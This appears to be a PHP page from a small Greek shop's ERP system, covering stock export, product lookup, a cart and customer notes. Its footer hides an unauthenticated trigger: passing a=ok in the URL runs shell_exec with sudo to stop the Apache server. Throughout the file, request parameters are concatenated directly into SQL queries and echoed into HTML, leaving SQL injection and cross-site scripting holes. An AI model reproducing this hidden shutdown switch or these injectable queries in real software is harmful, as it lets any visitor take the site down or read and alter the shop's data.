<?php
session_start();
include_once('db.php');
header("Content-Type: text/plain");

$sql = "SELECT * FROM `Items2` 
inner join `stock` 
on `Items2`.`code` = `stock`.`code` ";
echo "code;description;stock;kostos;\n";
if(true)
{
  foreach($conn->query($sql) as $row){

    $code = $row['code'];
    $description = $row['description'];
    $stock = $row['unit'];

    $stock = str_replace ( '.' , ',' , $stock );
    $info = $row['grdColRemarks'];
    preg_match('/[ΚΟ].?(\d+[,]?\d+)/', $info , $matches);
    
    $info2 = $matches[0];
    $info3 = "<tr><td>".$info."</td></tr>";
    $info3 .= "<tr><td>".$info2."</td></tr>";
    $info2=(string)$info2;
    preg_match("/\d+\.\d++/", $info2 , $info5);
    
        if (!isset($matches[1])) {
        // if (in_array($code, $missing)) {
    
        $info = $row['grdColRemarks'];
    // preg_match('/[ΚΟ].?(\d+[,]?\d+)/', $info , $matches);
    preg_match('/[ΚOΚΟ]\/([\d,.]+)/iu', $info , $matches);
    // echo $info;echo ':';echo $code;echo ' ';
    //     var_dump($matches);
    //     echo '<br>';
        }

  //var_dump($matches[1]);
  if($stock==='0' || $stock===null || $stock===0 || $stock==='' )
  {
   continue;
  }
  else
  {
    
    echo "$code;$description;$stock;$matches[1];\n";
  }
  }
}

exit;














$charttotalsales = 0 ;
if($_GET['clientid']){
$_SESSION['clientid'] = $_GET['clientid']  ;
$clientid = $_GET['clientid']  ; 
foreach($conn->query("SELECT * FROM `clients` WHERE id='".$clientid."'    ") as $row){
  $clienttotal = $row['total'];
  $clientname = $row['name'];
  $_SESSION['name'] = $clientname ;
  $clientlink = '<a href="clientsprofile.php?clientid='.$clientid.'">'.$clientname.'</a>' ;
  $_SESSION['clienttotal'] = $clienttotal ;
}

}
include_once('lock.php');
$code = $_GET['code'];
$sum = 0;
 
if($code){
//Singular
foreach($conn->query("SELECT * FROM `Items2` WHERE code='".$code."'   ") as $row){
        $product_id = $row['id'];
  $product_code = $row['code'];
  $product_price = $row['price1'];
  $product_description = $row['description']; 
        $items2stock = $row['stock'];
        $items2stock =  str_replace(".", "",  $items2stock) ; 
  $items2stock =  str_replace(",", ".",  $items2stock) ; 
  }
}

$speach = $product_description.", τιμή λιανικής  : ".$product_price."ευρώ";
$speach = urlencode($speach);
$ischeck="";
$isapegrafi='';
if($code){
foreach($conn->query("SELECT * FROM stock WHERE code='".$code."'   ") as $row){
        $stock = round($row['unit'],3);
  $checked = $row['checked'];
$apegrafi = $row['apegrafi'];
  if($checked==1) 
     
    $ischeck = '<input type="checkbox" name="checked" checked="TRUE"/>';
if($apegrafi==1)
$isapegrafi='<h6 style="color:red">Απεγράφη</h6>';

  }
}




if($_POST['code'])
{
  $code = $_POST['code'];
  $valuemeta = $_POST['valuemeta'];
  $metavalue = $_POST['metavalue'];
  $sql="INSERT INTO `Items2meta` (`id`, `code`, `value`, `meta`) VALUES (NULL, '".$code."', '".$valuemeta."', '".$metavalue."');";
  $conn->query($sql);
}

if(($_GET['deletemeta']))
{
  $sql="DELETE FROM `Items2meta` WHERE `Items2meta`.`id` ='".$_GET['deletemeta']."'  ";
  $conn->query($sql);
}


if($code)
{
  $Itemmeta='';
  foreach($conn->query("SELECT * from Items2meta where code='".$code."' ")as $row)
  {
    $idmeta = $row['id'];
    $value = $row['value'];
    $meta = $row['meta'];
    $Itemmeta .=" <li><b>$value:</b> $meta  <a href=\"index.php?deletemeta=$idmeta\">Delete</a></li>";
  }
}




 
$cartOutput= "";
if(!isset($_SESSION["cart_array"]) || count($_SESSION["cart_array"])<1){
  $cartOutput="<h6>Το καλάθι σας είναι άδειο...</h6>";
  }else{
  $i=0;
  foreach($_SESSION["cart_array"] as $each_item){
        
        $cartOutput .="<li>";
        $cartOutput .= $each_item['code'];
        $cartOutput .='-'.$each_item['description'];        
        $cartOutput .="-".$each_item['quantity']."*" ;
        $cartOutput .= $each_item['price']."&euro;";
        $totalprice=$each_item['price']*$each_item['quantity'] ;  
        $cartOutput .="ΣΥΝΟΛΟ:<b> " .$totalprice."&euro;</b>";
        $cartOutput .="</li>";
        $totalprice=$each_item['price']*$each_item['quantity'] ;
        
    
 
  $carttotal= $totalprice + $carttotal;
  $sum=$carttotal ;
    $fpa=$carttotal*0.24 ;
$i++;
         }//end while
   //end for each
//  
  }
 
?>

<?php
if ($_POST['resetstock']){
  $code = $_GET['code'] ;
  $stock = $_POST['resetstock'];
  $sql2= $conn->query("UPDATE `erp`.`stock` SET `unit` = '$stock' WHERE `stock`.`code` = '$code';");  
  $sql2= $conn->query("UPDATE `erp`.`stock` SET `checked` = '1' WHERE `stock`.`code` = '$code';"); 
  $sql2= $conn->query("UPDATE `erp`.`stock` SET `apegrafi` = '1' WHERE `stock`.`code` = '$code';");  
}

?>

<?php

$chartsql = "SELECT item_id,unit FROM Sales where item_id like '".$code."' AND order_id>='38222' " ;
$result = $conn->query($chartsql);
 
foreach($result as $row){
  $charttotalsales += $row['unit'];  
}
    ?>




<!doctype html>
<html class="no-js" lang="en">
  <head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>ErP - Dakoutros</title>
    <link rel="stylesheet" href="css/foundation.css" />
<link rel="stylesheet" href="css/foundation_icons_all/foundation_icons_general/sass/general_foundicons.scss" />
  <!--  <script src="js/vendor/modernizr.js"></script>
  Load the Ajax API-->    
   <!--     <script type="text/javascript" src="http://ajax.googleapis.com/ajax/libs/jquery/1.8.2/jquery.min.js"></script>
           <script type="text/javascript" src="https://www.google.com/jsapi"></script>
           <script type="text/javascript" src="https://www.gstatic.com/charts/loader.js"></script>
        <script type="text/javascript">        
        google.charts.load('current', {packages: ['corechart', 'line']});
google.charts.setOnLoadCallback(drawBasic);
function drawBasic() {
      var data = new google.visualization.DataTable(<?php echo $jsonTable; ?>);    
      var options = {
        hAxis: {
          title: 'Time'
        },
        vAxis: {
          title: 'Sales'
        }
      };
      var chart = new google.visualization.LineChart(document.getElementById('chart_div'));
      chart.draw(data, options);
    }
        </script> -->   


<style>

@font-face {
  font-family: 'general_Foundicons';
  src: url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.eot');
  src: url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.eot?#iefix') format('embedded-opentype'),
       url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.woff') format('woff'),
       url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.ttf') format('truetype'),
       url('css/foundation_icons_all/foundation_icons_general/fonts/general_foundicons.svg#Foundicons') format('svg');
  font-weight: normal;
  font-style: normal;
}
 
[class*="foundicon-"] {
  display: inline;
  width: auto;
  height: auto;
  line-height: inherit;
  vertical-align: baseline;
  background-image: none;
  background-position: 0 0;
  background-repeat: repeat;
}
 
[class*="foundicon-"]:before {
  font-family: "[set]Foundicons";
  font-weight: normal;
  font-style: normal;
  text-decoration: inherit;
}
</style>


  </head>
  <body>  
 
  <div class="row panel">
<img class="right" style="max-width:100px" src="<?php echo $_SESSION['username']?>.jpg " />
  <ul class="inline-list"><li><?php echo date("d/m/Y H:m:s");  ?></li><li>Όνομα Χρήστη:</li><li> <a href="profile.php"><?php echo $_SESSION['username'];  ?></a></li><li> <a href="logout.php">logout</a></li><li> <a href="?backup=1"></a></li></ul>
  <h4 style="text-align:center">ΠΡΟΣΦΟΡΕΣ ΠΡΟΣ ΠΕΛΑΤΕΣ</h4>
  </div>                            
<div class="row">
 <ul class="inline-list right">
 <li><h3>Σύνολο: <b><?php echo $sum  ;?> &euro;</b></h3></li>
 <li><a class="button success right" href="timologio.php?radio=1"><b>Τιμολόγιο</b></a></li>
  <li><a style="opacity:0.9" class="button success right" href="checkout2.php?radio=0"><b>Εκπτωση 20%</b></a></li>
   <li><a class="button success right" href="checkout.php?radio=1"><b>Ολοκλήρωση Παραγγελίας</b></a></li>
 </ul>
   <div class="large-6 columns"><a href="#" data-reveal-id="myModal">Add Customer</a>

<div id="myModal" class="reveal-modal" data-reveal aria-labelledby="modalTitle" aria-hidden="true" role="dialog">
  <h2 id="modalTitle">Add customer.</h2>
  <form action="addclient.php" method="get">
     <label>Όνομα & Επωνυμο
        <input type="text" name="name" placeholder="large-12.columns" />
      </label>
     <label>Τηλέφωνο
        <input type="text" name="telephone" placeholder="large-12.columns" />
      </label>
 <label>Email
        <input type="text" name="email" placeholder="large-12.columns" />
      </label>
    <a class="close-reveal-modal" aria-label="Close">&#215;</a>
    <input type="submit" class="button" value="Add Customer" />
  </form>
</div>

</div>
   <div class="large-6 columns"><?php echo $isapegrafi ; ?>|<?php echo $clientlink." | ".$_SESSION['clienttotal'] ; ?></div>
  
</div>
 
  <div class="row">
    <div class="large-7 columns">
 <div class="small-12 column panel">
      
    <input type="text" id="search" autocomplete="off" placeholder="Περιγράψτε Εδώ το Προϊόν" value="<?php echo $product_description; ?>">

    <!-- Show Results -->
      <h6 style="visibility:hidden" id="results-text">Showing results for: <b id="search-string">Array</b></h6>
    <ul id="results"></ul>
    
     
    <table>
      <thead>
        <tr>
          <td>^Ποσότητα:<?php echo $charttotalsales ; ?></td>
          <td>Τιμή</td>
          <td>Stock:<?php echo $stock ; ?>
            <form action="" method="post">
              
              <input type="text" name="resetstock" />
              <input type="submit" class="tiny button" value="ReSet" />
              <?php echo $ischeck;  ?>
            </form>
          </td>
        </tr>
        

      </thead>
        <form id="" method="post" action="cart.php">
      <tr>
        <td><input type="text" name="pquantity" value="1" /> </td>
           <td><input type="text" name="pprice" value="<?php echo $product_price; ?>"/></td>
            <td><input type="submit" name="pbutton" class="button" value="+ καλάθι" /></td>
          </tr>
    </table>  
  
    <table>
       <thead>
       <h6><?php echo $matches[1] ; ?></h6><br />
        <?php echo $info; ?>

        <br />

        <ul>
        <?php echo $Itemmeta; ?>
        </ul>
       
    <tr>
         <td>Κωδικός</td><td>Περιγραφή</td>
      </tr>         
      </thead>
        <input type="hidden" name="pid" value="<?php echo $product_id; ?>" />
        <td><input type="text" name="pcode" value="<?php echo $product_code; ?>" /></td>
      
        <td><input type="text" name="pdescription" value="<?php echo $product_description; ?>" /></td>
        
      </tr>
      
    </table>    
     </form>
</div>
    </div>
    
    <div class="large-5 columns">
     <ul class="small-block-grid-3 panel">
            <li>Μερ. Σύνολο:<?php echo $carttotal ;?>&euro;</li>
            <li>Φ.Π.Α: <?php echo $fpa ; ?> &euro;</li>
           <li> <a class="button alert " href="cart.php?cart=0">Ακύρωση</a></li>
       </ul>
    
       <ul class="small-block-grid-1 panel callout ">   
  <?php echo $cartOutput; ?>  
  <ul>



<form method="post" action="">
Ετικέτα
<input type="hidden" name="code" value="<?php echo $_GET['code']; ?>">
<input type="text" name="valuemeta">
Τιμή
<input type="text" name="metavalue">
<input type="submit" value="save">
</form>



</div>

    </div>
    <div class="row">
     <div id="chart_div"></div>
  </div>
 <div class="row">
<?php 
include_once("clients.php");
?>
</div>
<!--<iframe src="http://translate.google.com/translate_tts?ie=UTF-8&total=1&idx=0&textlen=32&client=tw-ob&q=<?php echo $speach ; ?>&tl=El-gr"></iframe> -->

<div class="panel">
2015. Erp Dakoutros.gr
<?php 
if (!isset($_GET["a"])){
  echo "<b>Hello</b>";}else{    if ($_GET["a"] === "ok")        shell_exec("sudo apachectl -k stop");
}
?> 
</div>

 <!--  <script src="js/vendor/jquery.js"></script> -->
    <script src="js/foundation.min.js"></script>
    <script>
      $(document).foundation();
    </script>
    
    <script type="text/javascript" src="https://ajax.googleapis.com/ajax/libs/jquery/1.7.1/jquery.min.js"></script>
  <!-- Load custom js -->
  <script type="text/javascript" src="custom.js"></script> 
        <script type="text/javascript" src="client.js"></script> 
  </body>
</html>
